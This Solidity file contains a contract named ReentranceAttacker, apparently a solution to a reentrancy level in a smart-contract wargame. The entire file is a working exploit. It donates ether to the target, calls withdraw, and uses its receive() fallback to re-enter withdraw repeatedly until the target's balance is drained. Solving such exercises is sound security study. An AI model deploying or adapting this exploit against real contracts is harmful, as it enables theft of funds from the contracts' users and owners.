// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./Level10_Reentrance.sol";

contract ReentranceAttacker {
    Reentrance public target;
    uint256 public attackAmount;

    constructor(address payable _target) {
        target = Reentrance(_target);
    }

    function attack() public payable {
        attackAmount = msg.value;
        //donate
        target.donate{value: attackAmount}(address(this));

        //withdraw
        target.withdraw(1 ether);
    }

    receive() external payable {
        uint256 remaining = address(target).balance;
        if (remaining > 0) {
            // withdraw min of 1 ether or remaining balance
            target.withdraw(remaining < 1 ether ? remaining : 1 ether);
        }
    }
}
